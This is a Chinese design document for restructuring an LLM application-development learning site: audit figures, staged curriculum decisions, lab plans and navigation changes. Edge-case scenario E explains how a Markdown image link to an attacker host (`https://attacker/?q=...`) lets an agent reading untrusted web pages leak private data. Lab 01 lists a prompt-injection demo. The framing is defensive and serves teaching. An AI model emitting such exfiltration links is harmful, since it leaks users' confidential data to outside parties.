# 全站深度重构设计树（Grill-with-Docs）

> **TL;DR**：原仓库 `Meko1/llm-interview-guide` 累计 255 篇 Markdown（48,260 行、161 万字符），但定位偏向「面试八股文合集」，存在 89 项扁平导航膨胀、136 篇薄弱短文（不足 180 行）、仅 16 个 Python 代码块、0 套可运行实验、75 处未渲染的 `$$` 公式与 3 处被 `ignoreDeadLinks: true` 掩盖的死链。本次重构通过四轮依赖展开的设计树，对 16 个核心架构决策逐一压力测试，确立「**四阶段学习图主线（`docs/learn/`）+ 5 套零依赖可运行实验（`labs/`）+ 全量保留并分组的参考手册库 + 自动化质量门禁**」的双层方案；所有决策均显式编号并附推荐答案与 ADR，后续任意分支均可独立推翻重选。

## 0. 问题速览（Summary Card）

| 维度 | 现状实证 / 改造基线 |
| --- | --- |
| 仓库基线 | Commit `fd65027`（`main`），281 个已跟踪文件，VitePress `1.6.4`，构建耗时 `17.61s` |
| 内容体量 | 255 篇 Markdown，48,260 行，1,612,733 字符（其中 `interview/` 占 89 篇、22,392 行、46.4%） |
| 实测缺陷 | `python` 代码块 16 个；`mermaid` 0 个；图片 5 张；`$$` 公式 75 处（未安装数学渲染插件）；`<180` 行短文 136 篇；死链 3 处 |
| 外部标杆 | `mlabonne/llm-course`（85,422 stars）、`NirDiamant/RAG_Techniques`（30,632 stars）、`chiphuyen/aie-book`（18,500 stars）、`datawhalechina/llm-universe`（14,368 stars）、`all-in-rag`、`hello-agents`、`happy-llm`、Anthropic Engineering、OpenAI Agents Guide、Applied LLMs |
| 执行模式 | `/goal` 自主长程执行 + `/grill-with-docs` 设计树与领域建模（`GLOSSARY.md` + `docs/adr/`） |
| 证据边界 | GitHub 5 个标杆项目星标数为 2026-12-03 实时抓取结果；后续读取因临时 SSL 中断停止重试，其余参考来自公开网页检索与仓库既有 Diff |

## 1. 结论先行（重构 ROI 排序）

| 档位 | 核心动作 | 预期收益 | 改造风险 | 对应 ADR |
| --- | --- | --- | --- | --- |
| P0 | 建立 `L1 入门 -> L2 基础 -> L3 进阶 -> L4 精通` 25 篇主线学习图 | 解决「不知从哪开始、学完不知是否过关」的核心痛点 | 低（新增路由，不破坏旧页） | [ADR-0001](/adr/0001-dual-layer-architecture-and-url-preservation), [ADR-0002](/adr/0002-four-stage-learning-graph-and-one-home-per-fact) |
| P0 | 实现 5 套零依赖可运行 Python 实验 + 自动化 `unittest` | 从纯阅读升级为可运行、可改参数、可断言验收的工程训练 | 低（离线 `--mock` 保障 CI 稳定） | [ADR-0003](/adr/0003-zero-dependency-python-labs-with-offline-mock-mode) |
| P0 | 重组顶栏（11 -> 6 项）与 `/interview/` 8 组折叠侧栏 | 彻底消除 89 项滚动下拉菜单与视觉压迫感 | 低（纯导航结构调整） | [ADR-0005](/adr/0005-grouped-reference-navigation-and-strict-link-gate) |
| P0 | 修复 3 处死链、关闭 `ignoreDeadLinks`、启用构建期数学渲染 | 75+ 处公式恢复可读，CI 永久阻断死链回归 | 低（静态构建期校验） | [ADR-0004](/adr/0004-static-svg-diagrams-and-build-time-math), [ADR-0005](/adr/0005-grouped-reference-navigation-and-strict-link-gate) |
| P1 | 新增 6 张主题自适应矢量 SVG 架构图 + 3 个交互式 Vue 组件 | 建立直觉级架构心智模型，支持学习进度勾选与公式交互计算 | 中（需验证 SSR 与暗黑模式） | [ADR-0004](/adr/0004-static-svg-diagrams-and-build-time-math) |
| P1 | 升级高频旧入口页、整合并去乱序 73 条未提交资源链接 | 承接既有搜索/书签流量，统一引导到四阶段主线 | 低（保留全部旧链接） | [ADR-0001](/adr/0001-dual-layer-architecture-and-url-preservation) |

## 2. 现状问题实证（重构前审计）

1. **数学公式未渲染**：仓库共出现 75 组 `$$...$$` 块级公式，但 `package.json` 仅依赖 `vitepress`，未配置 `markdown-it-mathjax3` 或 KaTeX，导致构建产物直接输出原始 LaTeX 字符串。
2. **导航严重扁平化**：`docs/.vitepress/config.mts` 中 `interview` 下拉菜单与侧边栏各自平铺 89 个条目，未按行业 Copilot、Agent 运行时、RAG、评测、推理高可用、安全合规分组。
3. **重文本、轻代码与可视化**：48,260 行正文里仅 16 个 Python 代码块、4 个 TS/JS 代码块、0 个 Java 代码块、5 张 SVG 图，学习者无法把概念落实为可运行代码。
4. **多头重复导致漂移**：同一主题散落 3 至 4 个目录（例如 MCP 4 处、上下文工程 4 处、Dify 工作流 4 处、Coding Agent 10 处），缺少 `Concept Home` 约束。
5. **内部计划文件暴露**：`docs/superpowers/` 下 20 份历史规划草稿直接参与 VitePress 静态构建。
6. **统计数据过期**：`HomeExtras.vue` 硬编码「65+ 深度文章 / 12 万字」，与实际 235+ 正文页、161 万字符严重不符。
7. **未提交改动需无损整合**：`docs/interview/resources.md` 存在 73 行高质量一手资源增量（含 1 行误落在页脚引用之后的 Vercel AI SDK 条目），必须完整保留并归类。

## 3. 四轮设计树反刍记录（Q1–Q16）

以下按依赖前沿（Frontier）分 4 轮展开。所有问题均措辞为「回答 yes 即采纳推荐方案」；在 `/goal` 自主模式下，当前实现已按推荐答案落地，如需变更任一节点可直接指出题号调整。

### Round 1：定位、边界与旧资产处置（根决策）

❓ **Q1 - 项目核心定位**：是否将项目从单一「大模型八股文面试题库」升级为「**大模型应用开发全栈指南（入门 -> 基础 -> 进阶 -> 精通 + 面试实战）**」，保留面试冲刺板块作为检验与求职出口，而非唯一主线？

➡️ **推荐（已采纳）**：是。应用开发能力是面试的根因，面试题只是应用能力在 45 分钟内的压缩采样；以四阶段工程能力为主线，同时保留并重组全部面试专题，覆盖学习与求职双场景。

---

❓ **Q2 - 既有 235+ 篇文档的去留**：面对 48,260 行既有文档（含 89 篇深度生产 playbook 与 136 篇短文），是否采用「**双层架构 + 全量 URL 保留**」（新建 `docs/learn/` 主线，保留并分组既有页面作为 Reference Vault），而不是清空删除旧目录？

➡️ **推荐（已采纳）**：是。既有 89 篇生产 playbook（如垂直 Copilot、持续进化、多租户控制面、记忆控制面）具备高工程密度，清空会造成严重信息损失并破坏所有历史外部链接。详见 [ADR-0001](/adr/0001-dual-layer-architecture-and-url-preservation)。

---

❓ **Q3 - 主线组织维度**：学习主线是否按「**掌握阶段 DAG（L1 入门 / L2 基础 / L3 进阶 / L4 精通）**」组织，并用角色路线叠加（后端转型 / 零基础 / 全栈 / 算法补工程 / 面试冲刺）满足不同背景，而不是按编程语言或框架拆成独立主目录？

➡️ **推荐（已采纳）**：是。Token、Prompt 契约、混合检索、评测驱动开发、Harness 循环是跨语言跨框架的稳定原理；按阶段组织可避免同一概念在 Python/Java/Go 目录里重复三遍。详见 [ADR-0002](/adr/0002-four-stage-learning-graph-and-one-home-per-fact)。

---

❓ **Q4 - 仓库内未跟踪的无关个人文件**：工作区存在 `outputs/`、`scripts/build_hrbp_docx.py`、`.llmr-build-*`、`.reach-*` 等未跟踪目录/文件，是否严格保持不动、不误删、不提交？

➡️ **推荐（已采纳）**：是。仅操作本项目文档、配置、实验与脚本，绝不触碰范围外的未跟踪文件。

---

### Round 2：课程深度、前沿范围与术语边界（依赖 Round 1）

❓ **Q5 - 四阶段能力边界如何切分**：是否采用如下严格可验收的能力台阶（而非模糊的「初级/高级」标签）？
- **L1 入门**：建立概率计算心智模型，理解 Token/上下文/解码/成本，调通流式 API，写出六槽位 Prompt Contract。
- **L2 基础**：掌握影响线上行为的底层原理（Attention/RoPE/KV Cache），交付严格 Schema 结构化输出、混合检索 RAG 与基础 EDD 评测集，封装异步流式服务。
- **L3 进阶**：掌握 Advanced RAG、Workflow vs Agent 与复合误差 $p^n$、Context Engineering 与 Memory、MCP/A2A 协议、2026 主流多语言框架选型、多 Agent 与 Coding Agent Harness。
- **L4 精通**：负责 Harness 持续进化双循环、LLM-as-a-Judge 校准与发布门禁、OWASP 2026 安全治理、微调决策（SFT/LoRA/DPO/GRPO/RLVR）、推理优化与容量规划、高可用网关与 FinOps、企业级垂直系统设计。

➡️ **推荐（已采纳）**：是。每一级都有明确的「独立交付物」和「可运行实验」作为通关门禁（Stage Gate）。

---

❓ **Q6 - 2025–2026 必纳入的前沿工程主题**：是否必须将以下业界已形成共识的新范式作为一级主线内容，而非附录花絮？
1. **Context Engineering** 与 **Context Rot**（替代窄义的「提示词技巧」）。
2. **Harness Engineering**（执行循环、权限闸门、沙箱、确定性验证器、在线/离线双循环进化）。
3. **MCP（Linux Foundation AAIF，JSON-RPC 2.0，2026 无状态演进）** 与 **A2A（跨 Agent 水平互操作）**。
4. **Evaluation-Driven Development（EDD）**、`pass@k` vs `pass^k`、Judge 偏差校准（Rogan-Gladen / Cohen's $\kappa$）。
5. **OWASP LLM Top 10:2026** 与 **OWASP Agentic Top 10（ASI）** 及「致命三要素（Lethal Trifecta）」。
6. **多语言框架全景**：手写循环、LangGraph、PydanticAI、OpenAI Agents SDK、Google ADK、Vercel AI SDK、Spring AI、ByteDance Eino、Dify/Coze/n8n。
7. **OpenTelemetry GenAI 语义约定** 与生产可观测性。

➡️ **推荐（已采纳）**：是。这些正是 2026 年把「聊天 Demo」和「生产级 AI 工程师」区分开的核心分水岭。

---

❓ **Q7 - 底层算法/训练篇幅在应用开发指南中的权重**：是否对 Transformer、反向传播、分布式训练等采用「**应用视角先导 + 原理深挖外链**」策略（在 L2/L4 讲清它们如何直接决定 TTFT、KV 显存、位置衰减、成本和微调 ROI，完整公式推导与手撕题外链到 `basics/`、`pretraining/`、`finetuning/` 与 `coding-problems`）？

➡️ **推荐（已采纳）**：是。应用工程师需要「能算显存、能调采样、能判微调 ROI、能定位长上下文退化」的因果模型，而不是在 L1 第一页被反向传播矩阵劝退。

---

❓ **Q8 - 唯一事实源与术语治理**：是否将 `GLOSSARY.md` 放在仓库根目录作为唯一术语源，站点页 `docs/meta/glossary.md` 通过 VitePress `<!--@include-->` 复用，并明确列出 `_Avoid_` 禁用混淆词（例如禁止把 `Workflow` 混称 `Agent`、禁止把 `KV Cache` 混称 `Semantic Cache`、禁止把原始聊天记录混称 `Memory`）？

➡️ **推荐（已采纳）**：是。杜绝双份维护导致的口径漂移。

---

### Round 3：动手实验与技术基建（依赖 Round 2）

❓ **Q9 - 动手实验的语言与依赖策略**：5 套 Capstone Labs 是否统一采用 **Python 3.11+ 纯标准库实现**，同时内置 OpenAI 兼容 HTTP 客户端（支持 OpenAI / DeepSeek / 通义千问 / Ollama / vLLM）和**确定性离线 `--mock` 模式**？

➡️ **推荐（已采纳）**：是。零 `pip` 冲突、零 API 费用即可 5 秒跑通全部实验与 `unittest` 回归测试，且切换环境变量即可实测真实模型。详见 [ADR-0003](/adr/0003-zero-dependency-python-labs-with-offline-mock-mode)。

---

❓ **Q10 - 5 套实验的精确覆盖范围**：是否按阶段梯度设计为：
- `Lab 01`（L1）：API 兼容客户端、SSE 流式解析、Token/成本计量、六槽位 Prompt Contract 与注入演示。
- `Lab 02`（L2）：严格 JSON Schema 校验器、错误反馈自动修复重试、迷你 EDD 评测器与基线 Diff 门禁。
- `Lab 03`（L2/L3）：从零实现多策略 Chunking（定长/递归/标题/父子）、BM25 + TF-IDF 向量检索、RRF 混合融合、多租户 ACL 预过滤、引用溯源核验与 Recall@K / MRR / nDCG@K 评测。
- `Lab 04`（L3）：从零实现工具调用 Agent 循环（步数/Token 预算、死循环检测、读写权限门禁、上下文压缩）+ 最小 JSON-RPC 2.0 MCP Server/Client + OTel 风格 Trace 导出。
- `Lab 05`（L4）：生产模型网关模拟器（复杂度路由、熔断器与多供应商 Failover、多租户精确/语义缓存、前缀缓存命中统计、令牌桶限流、FinOps 账本）+ LLM-as-a-Judge 校准计算器（TPR/TNR、Rogan-Gladen、Cohen's $\kappa$、`pass@k` vs `pass^k`）。

➡️ **推荐（已采纳）**：是。5 套实验把 L1 到 L4 最难靠「光看文章」掌握的工程机制全部落到可执行、可单测的代码上。

---

❓ **Q11 - 数学公式与架构图方案**：是否安装 `markdown-it-mathjax3` 开启 VitePress 构建期公式渲染，并为 6 张核心架构图生成暗黑/浅色双模式可读的静态 SVG（而非引入客户端 Mermaid 运行时）？

➡️ **推荐（已采纳）**：是。静态构建期渲染零水合风险、零首屏抖动、中文排版可控，且 SVG 可直接复用于 GitHub `README.md`。详见 [ADR-0004](/adr/0004-static-svg-diagrams-and-build-time-math)。

---

❓ **Q12 - 交互式学习体验组件**：是否在不引入第三方 UI 库的前提下，在 `docs/.vitepress/theme/components/` 新增 4 个轻量 Vue 3 组件？
1. `HomeExtras.vue`（升级）：构建期真实统计 + 交互式四阶段/五角色路线选择器。
2. `StageHeader.vue`：根据 frontmatter 自动渲染阶段徽章、预计阅读时间、前置章节、对应实验链接与学习目标。
3. `LearningChecklist.vue`：基于 `localStorage` 的关卡自测勾选与进度条（SSR 安全）。
4. `LlmCalculators.vue`：交互式计算器（支持切换：上下文预算与 Prompt Caching 省钱测算 / Agent 复合成功率 $p^n$ 测算 / KV Cache 显存估算）。

➡️ **推荐（已采纳）**：是。将静态阅读站升级为可互动、可算账、可追踪进度的工程学习工作台。

---

### Round 4：导航重组、旧页治理与质量门禁（依赖 Round 3）

❓ **Q13 - 顶栏与侧边栏信息架构**：是否将顶栏从 11 项精简为 **6 项**（`学习路线`、`入门与基础`、`进阶与精通`、`动手实验`、`专题百科`、`面试冲刺`），并将 `/interview/` 89 篇拆分为 **8 个可折叠语义分组**（总纲与冲刺、综合问答与场景、行业 Copilot 手册、RAG 与记忆专题、Agent 运行时与编排、Agent 安全与事务、框架与协议问答、评测与数据飞轮、推理网关与 FinOps、安全合规治理）？

➡️ **推荐（已采纳）**：是。单次下拉不超过 12 个条目，阅读焦点清晰。详见 [ADR-0005](/adr/0005-grouped-reference-navigation-and-strict-link-gate)。

---

❓ **Q14 - `docs/superpowers/` 的处理方式**：是否在 `docs/.vitepress/config.mts` 中配置 `srcExclude: ['superpowers/**']`，保留 git 历史但不再发布为公开网页？

➡️ **推荐（已采纳）**：是。内部计划稿不属于面向读者的正式文档。

---

❓ **Q15 - 死链与未提交资源页的修复**：是否修复审计发现的 3 处死链，将 `ignoreDeadLinks` 改为 `false`，并完整整合 `docs/interview/resources.md` 中 73 行未提交的高质量一手资源（修正落在页脚后的 Vercel AI SDK 行）？

➡️ **推荐（已采纳）**：是。并在 `package.json` 与 `.github/workflows/deploy.yml` 中接入 `npm run check` 与 `unittest`。

---

❓ **Q16 - 写作语态与视觉风格基线**：是否统一执行克制冷静的工程语态（禁用中文感叹号与夸张营销词、禁用中圆点分隔符、数值列右对齐、明确区分实证与推断），并采用温暖中性底色 + 深翠青工程强调色（延续原站品牌基因并去除廉价梯度堆砌）？

➡️ **推荐（已采纳）**：是。

## 4. 领域边界压力测试（Edge-Case Scenarios）

为防止概念混用，在编写正文前对 5 个高频边界场景做了裁决：

1. **场景 A：一个固定 3 步链（改写查询 -> 检索 -> 校验 JSON，失败重试 1 次）算 Agent 吗？**
   裁决：不算。控制流完全由开发者代码写死，属于 **Workflow**（带门禁的 Prompt Chaining）。只有当模型在运行时自主决定调用哪些工具以及何时结束循环时，才称 **Agent**。
2. **场景 B：把用户全部历史聊天记录写入向量库再召回，算 Memory 系统还是 Continuous Evolution？**
   裁决：都不是。无作用域、无过期、无用户同意与纠错机制的原始日志向量化只是「聊天记录检索」；**Memory** 要求结构化 `scope / kind / consent / status / expires_at`；**Continuous Evolution** 要求在线/离线隔离与独立 **Evaluation Gate**。
3. **场景 C：客户端开启了 `temperature=0`，能否保证线上输出 100% 可复现？**
   裁决：不能。GPU 浮点并行归约、服务端动态拼批（continuous batching）差异与 MoE 路由抖动都可能改变同分位 token（参见 `vLLM` 批次不变性特性）；确定性契约必须由 **Output Contract** 校验与版本血缘保障。
4. **场景 D：多租户 RAG 中，先把 HNSW 搜出 Top-10 再按 `tenant_id` 过滤，算安全隔离吗？**
   裁决：不算。后过滤（post-filtering）在严格权限下会导致召回不足（甚至返回 0 条），且索引层若混存高敏租户还会带来侧信道与删除滞后风险；必须使用预过滤、迭代扫描（如 pgvector v0.8 / Qdrant ACORN）或租户物理/分区隔离。
5. **场景 E：只读 Agent 同时能读内部 Confluence、抓取外部网页、并渲染 Markdown 图片 `![](https://attacker/?q=...)`，是否触发致命三要素？**
   裁决：触发。Markdown 外链图片请求本质上是**外部通信信道**，与私有数据访问、不可信网页输入叠加即构成 **Lethal Trifecta**，可在无写工具权限的情况下外泄机密。

## 5. Round 5：交互式 `/grill-me` 深度升级决议（Q17–Q24，2026-12-03 用户当面拍板）

在初版 2.0 验收后，经逐题交互面试收敛出第二期深度打磨方向：

| 题号 | 决策点 | 用户拍板结论 | 落地形态 |
| :---: | :--- | :--- | :--- |
| Q17 | 视觉审美方向 | 现代技术出版物风（Linear / Stripe Docs / Anthropic） | 暖白纸感 + 深炭暗黑、1px 精细描边、克制焦点光晕与编辑排版 |
| Q18 | 动画层次与边界 | 精致克制 + 关键高光动画（零外部依赖） | Hero 柔光网格、Linear 鼠标聚光描边、滚动交错入场、滑动 Tab 指示条、SVG 数据流动画、顶部阅读进度条、`prefers-reduced-motion` |
| Q19 | 主线「不写死」含义 | 声明式阶段配置 + Frontmatter 自动扫描 | `docs/learn/curriculum.json` + `curriculum.shared.ts` 自动驱动导航、侧栏与首页浏览器（支持 3/4/5/N 阶段） |
| Q20 | 主线与历史文档联动 | 双层联动自动挂载 | `docs/learn/` 为核心骨架，升级后的历史专题通过 `stageId` / `trackRole` 自动挂载到对应阶段 |
| Q21 | 历史文档覆盖范围 | 全量薄弱历史文档分批地毯式深写 | 对全部不足 185 行的历史页按模块扩写至 220–350 行生产级深度，同步 2025–2026 前沿 |
| Q22 | 历史页统一质量标准 | 生产工程 + 面试双优模板 | 现状校准 + 机制对比表 + 可读代码/算例 + 踩坑排障 + 动态挂载头 + 5–8 道分层追问 |
| Q23 | 重叠姊妹页分工 | 显式视角分工（互补不重复） | 保留全量 URL，明确原理直觉 / 生产落地 / 排障面试差异化主攻并文首互链 |
| Q24 | 执行与 Git 策略 | 连续全自动执行，改动留工作区不 `git commit` | 全程不触碰 `package-lock.json` 与范围外未跟踪文件，完成后统一交审 |

## 6. 待后续由维护者拍板的可选演进项

- 若后续希望支持多语言（英文版），可在 VitePress 中引入 `locales` 路由，先翻译 `docs/learn/` 25 篇主线而非 255 篇全站。
- 若后续希望接入真实 GPU 推理压测或 LangGraph/Spring AI 独立代码仓，建议作为 `labs-extra/` 可选子模块维护，保持主 `labs/` 的零依赖快跑属性。
- 若需定期更新 GitHub 标杆项目星标数，可增加手动触发的 GitHub Action 工作流，避免正文手填数字过期。

*分析依据：仓库 commit `fd65027` 全量静态审计、`agent-reach`（GitHub / Bilibili 渠道）与公开网页检索（截至 2026-12-03）；未包含私有内网监控数据。*
